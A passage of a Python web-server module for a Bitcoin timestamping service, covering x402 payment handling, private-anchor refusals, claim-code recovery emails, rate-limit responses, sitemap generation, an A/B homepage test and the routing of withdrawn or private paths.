            handler.send_header("Access-Control-Allow-Origin", "*")
            handler.send_header("Access-Control-Allow-Methods", "GET, OPTIONS")
            handler.send_header("Access-Control-Max-Age", "86400")
    except Exception:
        pass


def _read_content_length(handler: BaseHTTPRequestHandler) -> int:
    raw = handler.headers.get("Content-Length", "0") or "0"
    try:
        n = int(raw)
    except ValueError:
        return -1
    return n if n >= 0 else -1


# ── compression + caching helpers ──────────────────────────────────────

_COMPRESSIBLE_PREFIXES = (
    "text/", "application/json", "application/xml",
    "application/atom+xml", "application/javascript",
    "image/svg+xml",
)
_COMPRESS_THRESHOLD_BYTES = 512


def _client_accepts_gzip(handler: BaseHTTPRequestHandler) -> bool:
    enc = handler.headers.get("Accept-Encoding", "")
    return "gzip" in (token.strip().split(";")[0] for token in enc.split(","))


def _maybe_compress(
    handler: BaseHTTPRequestHandler,
    body: bytes,
    content_type: str,
) -> tuple[bytes, str | None]:
    """If the client accepts gzip and the payload is large enough + compressible,
    return (gzipped_body, "gzip"). Otherwise return (body, None)."""
    if len(body) < _COMPRESS_THRESHOLD_BYTES:
        return body, None
    if not any(content_type.startswith(p) for p in _COMPRESSIBLE_PREFIXES):
        return body, None
    if not _client_accepts_gzip(handler):
        return body, None
    import gzip
    compressed = gzip.compress(body, compresslevel=6)
    # If gzip didn't actually shrink it (rare for tiny payloads), skip.
    if len(compressed) >= len(body):
        return body, None
    return compressed, "gzip"


def _weak_etag(*, mtime: float, size: int) -> str:
    """Weak ETag from (mtime, size) — good enough for static files we serve."""
    import hashlib
    h = hashlib.sha256(f"{mtime}:{size}".encode()).hexdigest()[:16]
    return f'W/"{h}"'


# An earlier settle() for this authorization got no answer, or succeeded
# without a written record: the customer's money may have moved. Every
# refusal of that authorization says so instead of "nothing was charged" or
# "sign a fresh one" (reviews of a2d37d2 and 672be2f, 2026-09-30).
_X402_EARLIER_ATTEMPT_HINT = (
    "an earlier settlement attempt for this authorization may have moved "
    "your money; its outcome is not on record here. No anchor was made. If "
    "your wallet shows the transfer to the pay-to address, contact support "
    "with the transaction id before signing a fresh authorization.")


# Seconds a settlement_pending answer asks the buyer to wait before resending
# the identical request (finding D1). Base confirms in seconds; XRPL validates
# a ledger every 3-5 s.
_X402_PENDING_RETRY_SEC = 15


_X402_HELD_HINT = (
    "the settled payment is held, not lost: no calendar accepted this anchor, "
    "so it has no Bitcoin commitment. Once calendars recover, resend the "
    "identical request (the same payment payload and the same body fields) to "
    "redeem it without paying again; a changed body is refused, and there is "
    "no need to sign a fresh authorization.")


def _x402_held_charge_owner(headers, body: dict) -> str:
    """Read-only and never raises: the owner_id recorded for the HELD x402
    payment this request is the identical-request redemption of, else "".
    Used only to let such a redemption past the private gate: the charge was
    privacy-authorised when it was made, so a lapsed subscription must not
    strand it (review of ca45f33). A charge with no recorded owner gets ""
    and meets the gate as before (fail closed)."""
    try:
        parsed = x402.parse_payment_header(headers)
        if parsed is None:
            return ""
        _version, payment = parsed
        ident = x402.payment_identifier(payment)
    except ValueError:
        return ""   # a malformed header meets the private gate, as before
    # ClaimSetUnavailable propagates: the caller answers it with the same
    # 503 the main path gives. Read as "not held" it sent the payer to the
    # private-gate 402, whose advice changes the body and ends at "sign a
    # fresh one": a second payment for a charge that was redeemable
    # (review of d9d95e9).
    state, _record = x402.settlement_state(
        ident, x402.payment_digest(payment), x402.request_digest(body))
    return x402.charge_owner(ident) if state == "held" else ""


def _x402_had_earlier_attempt(ident: str) -> bool:
    try:
        return x402.unanswered_attempt(ident)
    except x402.ClaimSetUnavailable:
        return True   # unknown history reads as the careful case


def _x402_refund_review_body(tx, network: str, *, recorded: bool) -> dict:
    """An explicit facilitator failure tied to the original broadcast.
    The office must reconcile the actual transfer before making refunds.
    """
    hint = ("The facilitator reported a failure for this broadcast. No anchor was made. "
            "The actual transfer and any refund need office review. "
            "Contact support with the transaction id before signing a fresh authorization.")
    if not recorded:
        hint += " The office could not write the review record; keep the transaction id."
    return {
        "error": "x402 settlement requires office review",
        "x402_refund_review": True,
        "x402_transaction": tx,
        "x402_network": network,
        "hint": hint,
    }


# Callers that get the classic 429 past the free tier even with x402 armed.
# Our own pages: a browser marks its fetches Sec-Fetch-Site: same-origin, and
# one that sends no Fetch Metadata still sends Origin on a POST (the reference
# middleware likewise shows browsers a paywall page, not the 402). Our own
# shipped clients, by User-Agent: USB capture, the watch folder, the
# marketplace skill, the MCP server, the SDKs, the ACP seller and the GitHub
# Action all branch on 429, and copies already installed cannot be updated
# (review of 9b909c1: USB capture marked every file failed against the 402).
# Claiming one of these only opts a caller out of paying.
_X402_FIRST_PARTY_UA = ("orphograph-usb/", "orphograph-watch-folder/", "orphograph-skill/",
                        "orphographmcp/", "orphograph-python-sdk/", "orphograph-node/",
                        "orphographacp/", "orphograph-github-action/")


X402_OPT_IN_HEADER = "X-Orpho-X402"
_SINGLE_ANCHOR_PATH = "/api/anchor"
_PAID_ANCHOR_PATH = "/api/anchor/paid"
_PAID_ANCHOR_FIELDS = frozenset({"hash_hex", "sha512_hex", "client_label", "metadata"})


def _anchor_resource_url(path: str) -> str:
    return os.environ.get("SITE_URL", "https://orphograph.com").rstrip("/") + path


def _x402_resource_urls(payment: dict) -> tuple[object, object]:
    """The v2 resource echo and optional older requirements resource hint."""
    resource = payment.get("resource")
    accepted = payment.get("accepted")
    extra = accepted.get("extra") if isinstance(accepted, dict) else None
    return (resource.get("url") if isinstance(resource, dict) else None,
            extra.get("resource") if isinstance(extra, dict) else None)



def _x402_classic_caller(handler: BaseHTTPRequestHandler) -> bool:
    # A first-party client that can pay says so (2026-11-05, MCP 0.1.6 with
    # a payer key and a daily cap): it gets the payable 402, not the classic
    # 429. Only "accept" counts; anything else keeps the classic answer.
    if handler.headers.get(X402_OPT_IN_HEADER, "").strip().lower() == "accept":
        return False
    fetch_site = handler.headers.get("Sec-Fetch-Site", "").strip().lower()
    if fetch_site == "same-origin":
        return True
    if not fetch_site:
        origin = handler.headers.get("Origin", "").strip().rstrip("/").lower()
        site = os.environ.get("SITE_URL", "https://orphograph.com").strip().rstrip("/").lower()
        if origin and origin == site:
            return True
    return handler.headers.get("User-Agent", "").strip().lower().startswith(_X402_FIRST_PARTY_UA)


def _reject_private(handler: BaseHTTPRequestHandler, pack_consumed: bool,
                    pack_token: str | None) -> None:
    """Decline an anchor that asked for `private` we cannot grant.

    Both anchor endpoints used to compute `private and subscription_active`,
    which SILENTLY PUBLISHED a receipt the caller had explicitly asked to keep
    private. No error, no warning, and on the folder path the response did not
    even report the resulting privacy state, so the caller could not tell.

    Found live: the founder's own daily repo anchor sends `"private": True`
    (scripts/auto_anchor_repo.py) and its launchd job passes no API key, so
    every one of those anchors has been public.

    Publishing is not undoable. Retrying without `private` costs the caller
    one line. So this fails closed: no anchor is created, any pack credit is
    refunded, and the response says exactly what happened and how to proceed.
    """
    if pack_consumed and pack_token:
        credits.refund_credit(pack_token)
    _json_response(handler, 402, {
        "error": "private anchors require an active subscription",
        "detail": (
            "This request asked for private: true, and this caller is not "
            "subscription-authenticated. Rather than publish a receipt you "
            "asked to keep private, no anchor was created and nothing was "
            "submitted to the calendars."
        ),
        "how_to_proceed": (
            "Authenticate with an active subscription (session cookie or "
            "X-Orpho-Api-Key), or resend without `private` to anchor publicly."
        ),
        "private_requested": True,
        "private_granted": False,
        "credit_refunded": bool(pack_consumed),
    })


def _pack_recover_resend(addr: str) -> None:
    """Re-send `addr`'s claim codes that still hold anchors. Runs on its own
    thread after /api/pack/recover has answered, so nothing the caller can
    time depends on whether the address owns a pack.

    Each code goes to the address on its own ledger row, never to `addr`: the
    lookup lowercases, and a spelling that lowercases onto a buyer's address
    is not necessarily the buyer's mailbox."""
    try:
        holders = credits.find_claim_code_holders_by_email(addr)
    except Exception as e:  # noqa: BLE001
        # The caller already has its answer; a failure here reaches only the
        # log, and the address stays out of it.
        sys.stderr.write(f"[pack-recover] resend failed: {type(e).__name__}\n")
        return
    for code, holder in holders:
        # One try per code, as before the resend moved onto this thread: a
        # balance that will not parse or a send that raises for one code must
        # not stop the customer's other codes from going out. Neither the
        # address nor the code (a bearer credential) goes in the log.
        try:
            remaining = credits.balance(code)
            # Only re-send codes with anchors still on them — a fully spent
            # pack has nothing to reuse, and a "Pack of 0" notice would be
            # misleading.
            if remaining > 0:
                mailer.send_pack_claim_email(holder, code, remaining)
        except Exception as e:  # noqa: BLE001
            sys.stderr.write(f"[pack-recover] resend of one code failed: {type(e).__name__}\n")


GIFT_SOURCE_PREFIX = "stripe-gift:"


def _payment_recover_resend(ledger_row: dict, buyer: str, sid: str,
                            gift_message: str = "") -> None:
    """Send what /api/recover found for a paid card session. Runs on its own
    thread after the answer, as _pack_recover_resend does, so how long the
    answer takes does not depend on how many mails go out.

    The buyer's own pack: the code goes to the buyer's address exactly as
    Stripe holds it (the match is case-insensitive, and a bearer code must not
    follow a typed spelling to another mailbox).

    A gift (founder decision 2026-10-17): the code is the RECIPIENT's bearer
    credential, so it goes only to the address on its own ledger row, the
    recipient's. The buyer gets a notice naming the recipient masked and no
    code. A gift row with no usable address sends the code to nobody. The log
    never carries a code or a full address."""
    masked_sid = stripe_api.mask_session_ids(sid)
    try:
        claim_code = ledger_row["claim_code"]
        credit_count = ledger_row.get("credits_delta", 0)
        source = ledger_row.get("source") or ""
        if not (isinstance(source, str) and source.startswith(GIFT_SOURCE_PREFIX)):
            sent = mailer.send_pack_claim_email(buyer, claim_code, credit_count)
            sys.stderr.write(
                f"[recover] resent claim_code for session={masked_sid} "
                f"email={auth.mask_email(buyer)} email_sent={sent}\n")
            return
        holder = ledger_row.get("email")
        recipient = holder.strip() if isinstance(holder, str) else ""
        if not EMAIL_RE.match(recipient):
            recipient = ""
        code_sent = False
        if recipient:
            code_sent = mailer.send_pack_gift_email(
                to=recipient, from_email=buyer, claim_code=claim_code,
                credit_count=credit_count, message=gift_message.strip()[:500])
        notice_sent = mailer.send_gift_recovery_notice(
            buyer, auth.mask_email(recipient) if recipient else "")
        sys.stderr.write(
            f"[recover] gift session={masked_sid} buyer={auth.mask_email(buyer)} "
            f"recipient={auth.mask_email(recipient) if recipient else 'none'} "
            f"code_sent={code_sent} buyer_notice_sent={notice_sent}\n")
    except Exception as e:  # noqa: BLE001
        # The caller already has its answer; only the log hears of this.
        sys.stderr.write(
            f"[recover] resend failed for session={masked_sid}: {type(e).__name__}\n")


# Founder decision 2026-09-27 (10A): the account-level referral/affiliate
# program never worked end to end (the Stripe webhook cannot resolve its codes,
# nothing ever recorded a signup, no page offered it) and every GET wrote the
# code registry. Its endpoints answer 410. The Pack referral links that claim
# emails used to carry never reached a purchase either (drift audit
# 2026-10-01: no page we serve reads ?ref=), so the emails stopped offering
# them on 2026-10-17 and this answer no longer says they work.
_AFFILIATE_RETIRED = {
    "error": "The account referral program is retired.",
    "detail": "Pack referral links are retired too: following one adds no anchors.",
}


def _json_response(handler: BaseHTTPRequestHandler, status: int, payload: dict,
                   *, headers: tuple = ()) -> None:
    """`headers` are extra (name, value) pairs sent alongside the standard
    ones — e.g. x402's PAYMENT-RESPONSE, mirroring _send_rate_limited's
    identical parameter for the same reason (sign-out's Set-Cookie)."""
    body = json.dumps(payload, indent=2).encode("utf-8")
    ctype = "application/json; charset=utf-8"
    body, enc = _maybe_compress(handler, body, ctype)
    handler.send_response(status)
    handler.send_header("Content-Type", ctype)
    handler.send_header("Content-Length", str(len(body)))
    handler.send_header("Cache-Control", "no-store")
    if enc:
        handler.send_header("Content-Encoding", enc)
        handler.send_header("Vary", "Accept-Encoding")
    for name, value in headers:
        handler.send_header(name, value)
    _security_headers(handler)
    handler.end_headers()
    handler.wfile.write(body)


# What an intake answers when the address its caller typed, to sign in with,
# to be mailed at or to buy with, needs_lowercase(): auth.email_id lowers the
# address, so a spelling with an uppercase letter outside A-Z can share
# another mailbox's account id. Unsubscribe and team removal take such an
# address as before: refusing them would strand mail or a member already there.
_EMAIL_NEEDS_LOWERCASE = {"error": "email_needs_lowercase", "message": LOWERCASE_HINT}


def _refuse_email_needs_lowercase(handler: BaseHTTPRequestHandler) -> None:
    _json_response(handler, 400, _EMAIL_NEEDS_LOWERCASE)


def _send_rate_limited(handler: BaseHTTPRequestHandler, retry_seconds: int,
                       payload: dict, *, headers: tuple = ()) -> None:
    """Every 429 the server sends: `payload` as compact JSON (with
    retry_after_seconds), Retry-After, never cached. `headers` are extra
    (name, value) pairs, e.g. sign-out's cookie-clearing Set-Cookie.

    Nineteen answers built this by hand or through _json_response and had
    drifted: some sent no-store and some did not, and nine never sent
    Retry-After at all. tests/test_rate_limited_responses.py fails if the
    number 429 appears anywhere else in this module."""
    payload = {**payload, "retry_after_seconds": retry_seconds}
    body = json.dumps(payload).encode("utf-8")
    handler.send_response(429)
    handler.send_header("Content-Type", "application/json; charset=utf-8")
    handler.send_header("Retry-After", str(retry_seconds))
    handler.send_header("Cache-Control", "no-store")
    for name, value in headers:
        handler.send_header(name, value)
    handler.send_header("Content-Length", str(len(body)))
    _security_headers(handler)
    handler.end_headers()
    handler.wfile.write(body)


def _send_html(handler: BaseHTTPRequestHandler, status: int, html_body: str) -> None:
    body = html_body.encode("utf-8")
    ctype = "text/html; charset=utf-8"
    body, enc = _maybe_compress(handler, body, ctype)
    handler.send_response(status)
    handler.send_header("Content-Type", ctype)
    handler.send_header("Content-Length", str(len(body)))
    handler.send_header("Cache-Control", "public, max-age=300")
    if enc:
        handler.send_header("Content-Encoding", enc)
        handler.send_header("Vary", "Accept-Encoding")
    _security_headers(handler)
    handler.end_headers()
    handler.wfile.write(body)


def _send_xml(handler: BaseHTTPRequestHandler, status: int, xml_body: str, *, content_type: str = "application/xml; charset=utf-8") -> None:
    body = xml_body.encode("utf-8")
    body, enc = _maybe_compress(handler, body, content_type)
    handler.send_response(status)
    handler.send_header("Content-Type", content_type)
    handler.send_header("Content-Length", str(len(body)))
    handler.send_header("Cache-Control", "public, max-age=600")
    if enc:
        handler.send_header("Content-Encoding", enc)
        handler.send_header("Vary", "Accept-Encoding")
    _security_headers(handler)
    handler.end_headers()
    handler.wfile.write(body)


def _sitemap_lastmod(loc: str) -> str:
    """Honest <lastmod>: the served file's mtime, YYYY-MM-DD (UTC).

    Pages resolve to their .html sibling, directory paths to index.html;
    anything unresolvable falls back to the homepage's mtime.
    """
    from datetime import datetime, timezone
    rel = loc.lstrip("/")
    cand = WEB_DIR / (rel + "index.html") if loc.endswith("/") else WEB_DIR / rel
    if not cand.is_file():
        html = WEB_DIR / (rel + ".html")
        cand = html if html.is_file() else WEB_DIR / "index.html"
    ts = cand.stat().st_mtime
    return datetime.fromtimestamp(ts, timezone.utc).strftime("%Y-%m-%d")


def _build_sitemap() -> str:
    site = os.environ.get("SITE_URL", "https://orphograph.com").rstrip("/")
    # Canonical public-URL set — reconciled 2026-07-03 with the (previously
    # drifted) static web/sitemap.xml; a test pins the two in lockstep.
    # Lockstep between lists is not coverage: /pricing and 12 other indexable
    # pages were missing from all of them at once. The list is now also checked
    # against the pages themselves (test_sitemap_covers_every_indexable_page).
    urls: list[tuple[str, str]] = [
        ("/", "1.0"),
        ("/verify/", "0.9"),
        ("/pricing", "0.9"),
        ("/blog/", "0.8"),
        ("/learn", "0.8"),
        ("/dataset-provenance", "0.8"),
        ("/integrations", "0.7"),
        ("/accept", "0.7"),
        ("/standing-record", "0.5"),
        ("/lp/", "0.8"),
        ("/about", "0.7"),
        ("/about-the-office", "0.5"),
        ("/faq", "0.7"),
        ("/writers", "0.7"),
        ("/what-is-this", "0.6"),
        ("/anchor-output", "0.6"),
        ("/expense-report", "0.6"),
        ("/verify-js", "0.7"),
        ("/check", "0.7"),
        ("/lp/prove-photo-pre-ai", "0.7"),
        ("/lp/bitcoin-timestamp-file", "0.7"),
        ("/lp/c2pa-alternative", "0.7"),
        ("/lp/opentimestamps-explained", "0.7"),
        ("/lp/wedding-photographer-proof", "0.7"),
        ("/lp/manuscript-priority-date", "0.7"),
        ("/lp/screenshot-evidence-timestamp", "0.7"),
        ("/lp/ai-image-detector-vs-provenance", "0.7"),
        ("/lp/eu-ai-act-training-data", "0.7"),
        ("/lp/agent-receipts", "0.7"),
        ("/method", "0.6"),
        ("/method/architecture", "0.6"),
        ("/method/bitcoin-attestation", "0.6"),
        ("/method/evidence-law", "0.6"),
        ("/method/folder-merkle", "0.6"),
        ("/method/legal-recognition", "0.6"),
        ("/method/the-mit-verifier-annotated", "0.6"),
        ("/method/whitepaper", "0.6"),
        ("/method/why-filenames-are-not-stored", "0.6"),
        ("/docs", "0.7"),
        ("/docs/agents", "0.6"),
        ("/docs/api", "0.6"),
        ("/docs/webhooks", "0.6"),
        ("/docs/cli", "0.6"),
        ("/docs/sdk", "0.6"),
        ("/docs/quickstart", "0.6"),
        ("/docs/install", "0.6"),
        ("/docs/verify", "0.6"),
        ("/stats", "0.6"),
        ("/gift", "0.6"),
        ("/status", "0.5"),
        ("/security", "0.5"),
        ("/continuity", "0.5"),
        ("/ios", "0.5"),
        ("/mcp", "0.5"),
        ("/badge", "0.5"),
        ("/badge-demo", "0.4"),
        ("/press", "0.4"),
        ("/press-kit", "0.4"),
        ("/press-kit/orphograph-brand-guide", "0.3"),
        ("/roadmap", "0.4"),
        ("/changelog", "0.4"),
        ("/access", "0.6"),
        ("/pack", "0.6"),
        ("/construction/", "0.4"),
        ("/listings/", "0.4"),
        ("/matters/", "0.4"),
        ("/workpapers/", "0.4"),
        ("/blog/atom.xml", "0.4"),
        ("/blog/rss.xml", "0.4"),
        ("/signin", "0.3"),
        ("/recover", "0.3"),
        ("/terms", "0.3"),
        ("/privacy", "0.3"),
        ("/legal/", "0.3"),
        ("/legal/aup", "0.3"),
        ("/legal/contact-policy", "0.3"),
        ("/legal/dmca", "0.3"),
        ("/legal/trademark", "0.3"),
        ("/.well-known/security.txt", "0.3"),
        ("/humans.txt", "0.3"),
        ("/sitemap-image.xml", "0.3"),
        ("/press-kit/orphograph-press-kit.zip", "0.3"),
    ]
    # Blog posts publish through two paths — the md router (blog.list_posts)
    # and static long-form HTML files under web/blog/ — and either alone
    # under-lists the sitemap (7 static-only posts were missing before the
    # reconciliation). Union both, deduped, deterministic order.
    blog_slugs = {post["slug"] for post in blog.list_posts()}
    blog_dir = WEB_DIR / "blog"
    if blog_dir.is_dir():
        blog_slugs.update(f.stem for f in blog_dir.glob("*.html") if f.stem != "index")
    for slug in sorted(blog_slugs):
        urls.append((f"/blog/{slug}", "0.7"))
    lines = [
        '<?xml version="1.0" encoding="UTF-8"?>',
        '<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">',
    ]
    for path, prio in urls:
        # Emit clean URLs (the canonical form) — strip .html defensively so a
        # future list entry can never reintroduce a .html loc.
        loc = path[:-5] if path.endswith(".html") else path
        lines += [
            "  <url>",
            f"    <loc>{site}{loc}</loc>",
            f"    <lastmod>{_sitemap_lastmod(loc)}</lastmod>",
            f"    <priority>{prio}</priority>",
            "  </url>",
        ]
    lines.append("</urlset>")
    return "\n".join(lines)


def _ascii_word(value: str, extra: str = "_") -> bool:
    """True when every char is an ASCII letter or digit, or one of `extra`.

    str.isalnum() alone accepts any Unicode letter or digit (é, ٣, fullwidth),
    so an id that passed it could still be unsendable in an upstream URL: the
    HTTP client raised before connecting and the handler dropped the socket
    with no response instead of answering 400."""
    return value.isascii() and all(c.isalnum() or c in extra for c in value)


def _json_str(payload: dict, key: str) -> str:
    """payload[key] when it is a string, else "". A JSON body is the client's
    to shape: `{"email": 1}` is valid JSON, and `.strip()` on it raised out of
    the handler, which dropped the connection instead of answering 400.
    Handlers first reject a present field of the wrong type with
    _wrong_type_field, so "" here only ever means absent or null."""
    value = payload.get(key)
    return value if isinstance(value, str) else ""


def _wrong_type_field(payload: dict, *keys: str) -> str | None:
    """The first of `keys` present with a non-string, non-null value. Such a
    request answers 400: treating it as absent made {"team_name": 1} create a
    team called "My Team"."""
    for key in keys:
        value = payload.get(key)
        if value is not None and not isinstance(value, str):
            return key
    return None


def _ab_fraction() -> float:
    """ORPHO_AB_HOME as a fraction in [0, 1]; 0 (experiment off) when unset or
    unreadable. float() accepts "nan", "inf" and "1e400"; unclamped, the
    homepage split then raised on int(fraction * 10_000) for every visitor."""
    try:
        value = float(os.environ.get("ORPHO_AB_HOME", "0") or 0)
    except ValueError:
        return 0.0
    return min(1.0, max(0.0, value)) if math.isfinite(value) else 0.0


def _ab_counts_this_visitor(handler: BaseHTTPRequestHandler) -> bool:
    """A cookie-attributed A/B write is allowed: the experiment runs and the
    client is not a bot the split never assigns. The arm cookie is forgeable,
    so without this every cookie-bearing request wrote a row."""
    return _ab_fraction() > 0 and not _AB_BOT_RE.search(handler.headers.get("User-Agent", ""))


_AB_CAP_NOTICE = {"sent": False}


def _ab_log(event: str, variant: str, extra: dict | None = None) -> None:
    """Append one experiment record. Best-effort: analytics must never break serving."""
    try:
        from datetime import datetime, timezone
        if AB_LOG_PATH.exists() and AB_LOG_PATH.stat().st_size >= AB_LOG_MAX_BYTES:
            if not _AB_CAP_NOTICE["sent"]:
                _AB_CAP_NOTICE["sent"] = True
                sys.stderr.write(f"[ab] {AB_LOG_PATH.name} reached {AB_LOG_MAX_BYTES} bytes; "
                                 "experiment rows are no longer recorded\n")
            return
        # v2: one row per page view. Rows before it counted the page's own
        # .css/.js and redirect hops too, and were written with the test off.
        rec = {"ts": datetime.now(timezone.utc).isoformat(timespec="seconds"),
               "event": event, "variant": variant, "v": 2}
        if extra:
            rec.update(extra)
        with open(AB_LOG_PATH, "a", encoding="utf-8") as f:
            f.write(json.dumps(rec, separators=(",", ":")) + "\n")
    except Exception:
        pass


def _ab_cookie_variant(handler: BaseHTTPRequestHandler) -> str | None:
    """The visitor's experiment arm, or None when unassigned/invalid."""
    try:
        jar = SimpleCookie()
        jar.load(handler.headers.get("Cookie", ""))
        morsel = jar.get(AB_HOME_COOKIE)
        value = morsel.value if morsel else ""
        return value if value in ("cream", "dark") else None
    except Exception:
        return None


def _serve_ab_home(handler: BaseHTTPRequestHandler) -> bool:
    """Cream-vs-dark homepage split at "/". Returns True when this function
    wrote the response; False → caller falls through to the normal cream
    homepage (experiment off, bot traffic, or unreadable variant document).
    Both arms are served with no-store so shared caches can't bleed arms.
    """
    fraction = _ab_fraction()
    if fraction <= 0:
        return False
    if _AB_BOT_RE.search(handler.headers.get("User-Agent", "")):
        return False
    variant = _ab_cookie_variant(handler)
    newly_assigned = variant is None
    if newly_assigned and handler._is_head():
        # A cookieless HEAD is a probe, not a visitor: no arm, no view, no
        # cookie. It is described with the plain homepage, as bots get. It
        # still carries the headers that make GET uncacheable across arms,
        # so a cache or link checker revalidating from HEAD does not learn a
        # single-representation story that GET contradicts. (Content-Length
        # is the plain page's: which arm a later GET draws is not knowable.)
        # A returning visitor's HEAD is described from their arm below.
        try:
            plain = (WEB_DIR / "index.html").read_bytes()
        except OSError:
            return False
        handler.send_response(200)
        handler.send_header("Content-Type", "text/html; charset=utf-8")
        handler.send_header("Content-Length", str(len(plain)))
        handler.send_header("Cache-Control", "no-store")
        handler.send_header("Vary", "Cookie")
        _security_headers(handler)
        handler.end_headers()
        handler.wfile.write(plain)
        return True
    if newly_assigned:
        variant = "dark" if secrets.randbelow(10_000) < int(fraction * 10_000) else "cream"
    # Dark is now the canonical homepage (served as the static index.html); the
    # "cream" arm serves the archived index-cream.html so a re-enabled A/B still
    # compares the cream design against the live dark one.
    doc = WEB_DIR / ("v2/index.html" if variant == "dark" else "index.html")
    try:
        body = doc.read_bytes()
    except OSError:
        return False
    # Log before any response bytes go out, so a client that has received
    # the body can rely on the view record existing (mirrors checkout_view).
    if not handler._is_head():
        _ab_log("home_view", variant, {"new": newly_assigned})
    handler.send_response(200)
    handler.send_header("Content-Type", "text/html; charset=utf-8")
    handler.send_header("Content-Length", str(len(body)))
    handler.send_header("Cache-Control", "no-store")
    handler.send_header("Vary", "Cookie")
    if newly_assigned:
        cookie = f"{AB_HOME_COOKIE}={variant}; Max-Age=2592000; Path=/; SameSite=Lax; HttpOnly"
        if COOKIE_SECURE:
            cookie += "; Secure"
        handler.send_header("Set-Cookie", cookie)
    _security_headers(handler)
    handler.end_headers()
    handler.wfile.write(body)
    return True


# Files that live under web/ but must never be publicly reachable.
# web/** ships wholesale, so anything dropped in there is served by default —
# internal design mockups and superseded pages included. Audited 2026-07-26:
# /_mockups/{A_pure,B_broadsheet,C_instrument} and /index-legacy were all
# returning 200 to the open internet, carrying claim wording that contradicts
# the canonical pages.
#
# Matched against the path with any .html suffix stripped, because pages are
# served at clean extensionless URLs — /index-legacy and /index-legacy.html are
# the same document and both must 404.
_PRIVATE_PATH_PREFIXES = ("_mockups/",)
_PRIVATE_PATH_EXACT = frozenset({"index-legacy"})


# Withdrawn pages, matched by PREFIX so every path under the withdrawn
# subtree answers Gone -- not just the handful of URLs that were ever
# directly linked. A hand-typed tuple of three exact strings per withdrawal
# (the original form of this check, for /inspection on 2026-09-18 and
# /practice on 2026-09-19) missed the clean-URL siblings _serve_static
# resolves for any subdirectory: /<prefix>/index (extensionless) and
# /<prefix>/index.css (or any other asset that lived beside index.html)
# fell through to the static-file fallback and answered 404, not 410 --
# live on production for /inspection/index and /inspection/index.css since
# the day of that withdrawal (code review finding, 2026-09-19, PR #255).
#
# /verticals (founder decision 2026-09-28): /verticals/<slug>.html was rendered
# from config/verticals/*.yml. Production answered 404 only because the image
# ships without config/; any tree with config/ served the full pages. Retired
# with its renderer, so the subtree says Gone wherever the server runs.
#
# /one-pager and /vs/c2pa (founder decision 2026-09-28): indexable pages that
# nothing linked to. Retired and their files deleted. Both were flat files
# (web/one-pager.html beside web/one-pager.css), not directories, which is why
# the match below also covers "<prefix>.": the .html spelling and the
# stylesheet that sat beside the page.
WITHDRAWN_PATH_PREFIXES = ("/inspection", "/practice", "/verticals",
                           "/one-pager", "/vs/c2pa")


def _is_withdrawn_path(path: str) -> bool:
    """True if `path` names a withdrawn page or anything under it.

    Exact match OR startswith(prefix + "/"): "/practice", "/practice/",
    "/practice/index", "/practice/index.css" and "/practice//" (a TRAILING
    empty segment under the prefix) are all withdrawn. "/practicex" is a
    different path that merely shares the prefix's characters and is not.

    OR startswith(prefix + "."): a page that was a flat file answered at
    "/one-pager.html" too (a 301 to the clean URL) and had its stylesheet
    at "/one-pager.css". The dot is what keeps this narrow: a bare
    startswith(prefix) would also take a live sibling that merely extends
    the name, and "/vs/c2pax" stays a different path.
    `path` is expected pre-normalised the way do_GET already normalises it
    (query string stripped); no further normalisation happens here.

    A LEADING double slash ("//practice/") is not handled here and does
    not need to be: stdlib http.server's parse_request() already collapses
    it to a single "/" before self.path is ever set (gh-87389, an
    open-redirect mitigation upstream of this function), so this function
    never sees that shape from a real request.
    """
    return any(path == p or path.startswith((p + "/", p + "."))
               for p in WITHDRAWN_PATH_PREFIXES)


def _is_private_path(rel_path: str) -> bool:
    """True if this static path is internal-only and must 404 publicly."""
    # Normalise FIRST: _serve_static resolves the path on disk AFTER this
    # check, so "./_mockups/x" or "a/../_mockups/x" would pass a raw string
    # match and still resolve to the private file. posixpath.normpath collapses
    # both; anything that escapes upward is private by definition.
    p = posixpath.normpath("/" + rel_path.lstrip("/")).lstrip("/")
    if p.startswith(".."):
        return True
    if p.endswith(".html"):
        p = p[: -len(".html")]
    p = p.rstrip("/")
    if p in _PRIVATE_PATH_EXACT:
        return True
    return any(p == pre.rstrip("/") or p.startswith(pre)
               for pre in _PRIVATE_PATH_PREFIXES)


# ─── the retired direct-BTC order rail ──────────────────────────────────────
#
# Founder decision 2026-09-19: the direct on-chain rail (customer sends BTC to
# a per-order address; the office watched mempool.space and minted a claim
# code) is withdrawn. It was never configured in production and never
# processed an order. The code that issued addresses and created orders is
# deleted, not dormant — see tests/test_direct_btc_rail_is_gone.py.
#
# 410 and not 404, for the same reason /inspection says Gone: /buy sat in both
# sitemaps at priority 0.8 and /api/btc-order/<id>/qr.svg was published API
# documentation, so these URLs are in indexes and in third-party code. A
# crawler drops a Gone page and its cached snippet far sooner than a Not Found,
# and a caller reading 410 knows to stop rather than to retry.
#
# NOT retired here, and each a separate decision: OpenTimestamps Bitcoin
# ANCHORING (the product), the L402/Lightning rail (/api/ln/quote — retired
# on its own on 2026-09-28, see _LIGHTNING_RETIRED below), and the hosted
# crypto processor (/pay/crypto, /api/nowpayments/* — live).
# ASCII ONLY, and this is load-bearing. The reason phrase is written into the
# HTTP status line, which the stdlib encodes latin-1; an em dash here raised
# UnicodeEncodeError inside send_error and the server closed the connection
# with no response at all — a retired route that answers nothing, not 410.
# tests/test_direct_btc_rail_is_gone.py drives every path over the wire, which
# is how this was caught; test_the_reason_phrase_survives_the_status_line
# pins the encoding directly.
_RETIRED_BTC_MESSAGE = "Gone: the direct Bitcoin payment rail was withdrawn"

# NOT RETIRED, and this cost a paying customer a confirmation page once:
# /buy and /buy/<order_id> were TWO URLs on ONE document (web/buy.html).
# Bare /buy is the card buyer's post-Checkout landing — _handle_stripe_checkout
# builds it as Stripe's success_url — and fell through to the static handler.
# Only /buy/<order_id>, matched by the "/buy/" PREFIX, ever belonged to the BTC
# rail. Retiring the bare path put a 410 in front of every card buyer who
# finished paying. Keep /buy, /buy.html, /buy.js and /buy.css out of this set.
_RETIRED_BTC_EXACT = frozenset({
    "/pay/btc", "/pay/btc.html", "/pay/btc.css", "/pay-btc.js",
    "/api/btc/price", "/api/buy-btc", "/api/btc/claim",
    # No-id forms of the order API. Without these they fall to the static
    # handler and answer 404, which tells a caller "wrong URL" rather than
    # "this is gone".
    "/api/btc-order",
})
# Prefix-matched, so every id under them is covered. Spelled WITH the trailing
# slash on purpose: "/buy/" cannot match /buying-guide (that would need
# "/buy"), and it leaves the bare /buy card-confirmation page alone.
